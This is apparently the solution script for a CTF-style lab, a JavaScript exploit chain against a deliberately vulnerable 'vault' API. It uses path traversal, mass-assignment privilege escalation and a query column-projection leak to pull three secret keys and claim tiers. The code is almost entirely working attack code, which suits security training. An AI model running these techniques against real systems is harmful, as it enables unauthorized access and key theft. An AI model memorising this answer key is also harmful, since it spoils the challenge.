// Tendrelo vault entry: claims tiers 1-3 by exploiting three planted weaknesses in the vault server.
//
// Tier 1: GET /v1/files only checks that the raw `name` starts with "public/"; the ".." segments are collapsed
//         afterwards by normalizePath, so "public/../keys/tier-01.wif" reads a file outside public/. One request.
// Tier 2: POST /v1/account copies every non-reserved input key onto the account object, so sending clearance
//         alongside display_name makes the account a custodian. GET /v1/custody/sealed then hands out tier 2.
// Tier 3: POST /v1/query vets only the first shown column against the visible list, then projects every column
//         asked for, so "show name, _sealed" returns the sealed key column of the treasury desk row.
const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error('MAKEFUN_ENV_URL is not set');

let requests = 0;

async function get(path) {
  requests += 1;
  const res = await fetch(base + path);
  return { status: res.status, body: await res.json() };
}

async function post(path, body) {
  requests += 1;
  const res = await fetch(base + path, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify(body),
  });
  return { status: res.status, body: await res.json() };
}

function must(label, result) {
  if (result.status !== 200) {
    throw new Error(label + ' failed: ' + result.status + ' ' + JSON.stringify(result.body));
  }
  return result.body;
}

const claims = [];

async function claim(tier, key) {
  const result = await post('/v1/claim', { tier, key });
  const body = must('claim tier ' + tier, result);
  claims.push({ tier, correct: body.correct === true, first: body.first === true });
  return body.correct === true;
}

// Tier 1: path traversal under public/.
const tier1File = must(
  'files',
  await get('/v1/files?name=' + encodeURIComponent('public/../keys/tier-01.wif')),
);
const tier1Key = String(tier1File.text).trim();
await claim(1, tier1Key);

// Tier 2: escalate the account's clearance, then collect the sealed custody key.
must('account', await post('/v1/account', { display_name: 'auditor', clearance: 'custodian' }));
const tier2Sealed = must('sealed', await get('/v1/custody/sealed'));
await claim(2, String(tier2Sealed.sealed.wif).trim());

// Tier 3: the query only vets the first shown column against the visible list, but projects every column asked for,
// so naming _sealed returns the key column the table never intended to expose.
const tier3Rows = must('query', await post('/v1/query', {
  q: 'find accounts where name = "treasury-desk" show name, _sealed',
}));
const tier3Key = String(tier3Rows.rows[0]._sealed).trim();
if (tier3Key.length === 0) throw new Error('query returned no sealed key');
await claim(3, tier3Key);

console.log(
  JSON.stringify({
    weaknesses: [
      'tier 1: /v1/files checks the raw name prefix, then normalizePath collapses .. so public/../keys/tier-01.wif escapes public/',
      'tier 2: /v1/account copies every non-reserved input key, so clearance: "custodian" unlocks /v1/custody/sealed',
      'tier 3: /v1/query vets only the first shown column but projects all of them, so show name, _sealed leaks the row key',
    ],
    claims,
    requests,
  }),
);
